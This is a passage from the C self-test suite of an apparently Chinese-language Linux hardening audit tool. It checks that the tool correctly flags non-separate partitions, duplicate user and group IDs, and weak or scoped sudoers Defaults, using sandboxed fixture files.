        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "nullok"));
        free(c); free(p);
    }
}

static void test_separate_partitions(void)
{
    const struct check_item *it = find_item("separate_partitions");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.partitions]\nrequired =\n");
    vwfile("/proc/mounts", "/dev/sda1 / ext4 rw 0 0\n/dev/sda2 /home ext4 rw 0 0\n");
    CHECK(scan_has_status(it, F_WARN, "/var 不是独立分区"));
    CHECK(scan_has_status(it, F_WARN, "/var/log 不是独立分区"));
    CHECK(!scan_has(it, "/home 不是独立分区"));
    CHECK(scan_status(it) == F_WARN);         /* D 类：只报告，绝不判 FAIL */
    CHECK(fix_returns(it, 2));
    vwfile("/proc/mounts",
           "/dev/sda1 / ext4 rw 0 0\n/dev/sda2 /home ext4 rw 0 0\n/dev/sda3 /var ext4 rw 0 0\n"
           "/dev/sda4 /var/tmp ext4 rw 0 0\n/dev/sda5 /var/log ext4 rw 0 0\n");
    CHECK(scan_status(it) == F_PASS);
    /* /var 前缀不得误匹配 /variable 这类挂载点 */
    vwfile("/proc/mounts", "/dev/sda1 / ext4 rw 0 0\n/dev/sda3 /variable ext4 rw 0 0\n");
    CHECK(scan_has_status(it, F_WARN, "/var 不是独立分区"));
    set_cfg("[linux.partitions]\nrequired = /srv\n");
    CHECK(scan_has_status(it, F_WARN, "/srv 不是独立分区"));
    set_cfg("[linux.partitions]\nrequired =\n");
    vrm("/proc");
}

static void test_duplicate_ids(void)
{
    const struct check_item *it = find_item("duplicate_ids");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/passwd", "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n");
    vwfile("/etc/group", "root:x:0:\nalice:x:1000:\n");
    vwfile("/etc/shadow", "root:!:19000:0:99999:7:::\nalice:!:19000:0:99999:7:::\n");
    CHECK(scan_status(it) == F_PASS);
    vwfile("/etc/passwd", "root:x:0:0::/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\nalice:x:1001:1000::/home/a2:/bin/bash\n");
    vwfile("/etc/group", "root:x:0:\nalice:x:1000:\nstaff:x:1000:\nroot:x:2000:\n");
    CHECK(scan_has_status(it, F_WARN, "重复用户名：alice"));
    CHECK(scan_has_status(it, F_WARN, "重复 GID 1000"));
    CHECK(scan_has_status(it, F_WARN, "重复组名：root"));
    CHECK(scan_status(it) == F_WARN);        /* D 类：只报告 */
    CHECK(fix_returns(it, 2));
}

/* sudoers_hardening：按 sudoers 实际语义判定（否定/后者覆盖/作用域/include 生效范围） */
static void test_sudoers_semantics(void)
{
    const struct check_item *it = find_item("sudoers_hardening");
    CHECK(it != NULL);
    if (!it) return;
    vrm("/etc/sudoers.d");
    /* 否定写法不是"已设置"（旧实现 strstr 会把 !use_pty 当成 PASS） */
    vwfile("/etc/sudoers", "root ALL=(ALL) ALL\nDefaults !use_pty\nDefaults logfile=\"/var/log/sudo.log\"\n");
    CHECK(scan_has_status(it, F_FAIL, "未设置 Defaults use_pty"));
    CHECK(scan_has_status(it, F_PASS, "已设置 Defaults logfile"));
    /* 后出现者覆盖先出现者 */
    vwfile("/etc/sudoers", "Defaults use_pty\nDefaults !use_pty\nDefaults logfile=/x\n");
    CHECK(scan_has_status(it, F_FAIL, "未设置 Defaults use_pty"));
    vwfile("/etc/sudoers", "Defaults !use_pty\nDefaults use_pty\nDefaults logfile=/x\nDefaults timestamp_timeout=15\nDefaults passwd_tries=3\n");
    CHECK(scan_status(it) == F_PASS);
    /* 一行多选项 + 行尾注释 */
    vwfile("/etc/sudoers", "Defaults use_pty, logfile=\"/var/log/sudo.log\", timestamp_timeout=15, passwd_tries=3   # CIS\n");
    CHECK(scan_status(it) == F_PASS);
    CHECK(fix_returns(it, 2));                  /* 已生效：不重复追加 */
    /* 作用域 Defaults 不计入全局，但要 WARN 提示人工复核 */
    vwfile("/etc/sudoers", "Defaults:alice !use_pty\nDefaults@host1 !logfile\nDefaults!/bin/ls !use_pty\nDefaults>root !use_pty\n");
    CHECK(scan_has_status(it, F_WARN, "存在 4 条作用域 Defaults"));
    CHECK(scan_has_status(it, F_FAIL, "未设置 Defaults use_pty"));
    vwfile("/etc/sudoers", "Defaults use_pty\nDefaults logfile=/x\nDefaults:alice !use_pty\n");
    CHECK(scan_has_status(it, F_WARN, "存在 1 条作用域 Defaults"));
    CHECK(scan_has_status(it, F_PASS, "已设置 Defaults use_pty"));
    /* 只读 include 到的文件：无 include 指令时 sudoers.d 不生效 */
    vwfile("/etc/sudoers", "root ALL=(ALL) ALL\n");
    vwfile("/etc/sudoers.d/90-hardening", "Defaults use_pty\nDefaults logfile=/x\nDefaults timestamp_timeout=15\nDefaults passwd_tries=3\n");
    CHECK(scan_has_status(it, F_FAIL, "未设置 Defaults use_pty"));
    CHECK(scan_has_status(it, F_WARN, "但 /etc/sudoers 没有 @includedir"));
    /* @includedir / #includedir 两种写法都是指令（后者形似注释） */
    vchmod("/etc/sudoers.d", 0750); /* deep14 sudoers.d 750 基线 */
    vwfile("/etc/sudoers", "root ALL=(ALL) ALL\n@includedir /etc/sudoers.d\n");
    CHECK(scan_status(it) == F_PASS);
    vwfile("/etc/sudoers", "root ALL=(ALL) ALL\n#includedir /etc/sudoers.d\n");
    CHECK(scan_status(it) == F_PASS);
    /* includedir 内含 '.' 或以 '~' 结尾的文件被 sudo 忽略 */
    vrm("/etc/sudoers.d");
    vwfile("/etc/sudoers.d/90-hardening.bak", "Defaults use_pty\nDefaults logfile=/x\n");
    vwfile("/etc/sudoers.d/91-old~", "Defaults use_pty\nDefaults logfile=/x\n");
    CHECK(scan_has_status(it, F_FAIL, "未设置 Defaults use_pty"));
    /* includedir 内按名字排序，后者覆盖前者 */
    vrm("/etc/sudoers.d");
    vwfile("/etc/sudoers.d/10-a", "Defaults use_pty\nDefaults logfile=/x\n");
    vwfile("/etc/sudoers.d/20-b", "Defaults !use_pty\n");
    CHECK(scan_has_status(it, F_FAIL, "未设置 Defaults use_pty"));
    vrm("/etc/sudoers.d");
    vwfile("/etc/sudoers", "root ALL=(ALL) ALL\n");
}

/* 回归：无 /etc/ssh 时 ssh_host_key_perms 的 fix 是"不适用"(2)，不是失败(1) */
static void test_ssh_host_key_perms_no_dir(void)
{
    const struct check_item *it = find_item("ssh_host_key_perms");
    CHECK(it != NULL);
    if (!it) return;
    vrm("/etc/ssh");
    CHECK(scan_status(it) == F_UNSUPPORTED);
    CHECK(fix_returns(it, 2));
}

static void test_v2_supplement(void)
{
    test_ssh_host_key_perms_no_dir();
    test_sudoers_semantics();
    test_mta_local_only();
    test_login_screen_hardening();
    test_legacy_components();
    test_bluetooth_service();
    test_pam_unix_hardening();
    test_separate_partitions();
    test_duplicate_ids();
}

int run_linux3_selftests(void)
{
    char tmpl[] = "/tmp/ccs-selftest3-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_linux3: mkdtemp failed\n");
        return 1;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    g_devnull = fopen("/dev/null", "w");
    if (!g_devnull) g_devnull = fopen("/dev/null", "w");

    setup_vroot();

    test_registry();
    test_empty_passwd_delta();
    test_admins();
    test_group_members();
    test_uid0();
    test_hidden_users();
    test_root_lock();
    test_kernel_modules();
    test_sysctl_entry_semantics();
    test_sysctl_fake_root();
    test_umask();
    test_mounts();
    test_grub();
    test_pkg_tamper();
    test_system_hardening();
    test_log_health();
    test_orphan_files();
    test_media_files();
    test_answer_files();
    test_suspicious_files();
    test_symlinks();
    test_web_root();
    test_client_hygiene();
    test_autostart();
    test_prohibited_software();
    test_listening_ports();
    test_persistence_shell();
    test_updates();
    test_apt_sources();
    test_firewall();
    test_hosts();
    test_resolv();
    test_sshd();
    test_security_tools();
    test_auditd_rules();
    test_fail2ban();
    test_ssh_brute();
    test_chrome_policies();
    test_firefox_policies();
    test_user_apps();
    test_default_browser();
    test_runtimes();
    test_run_cap_rc();
    test_screen_lock();
    test_apparmor_delta();
    test_desktop_delta();
    test_v2_supplement();

    printf("selftest_linux3: %d/%d PASS", g_pass, g_pass + g_fail);
    if (g_fail) printf("，%d FAIL", g_fail);
    printf("\n");
    unsetenv("CCS_AUDIT_ROOT");
    rm_rf(g_sandbox);
    if (g_devnull != stderr) fclose(g_devnull);
    return g_fail;
}
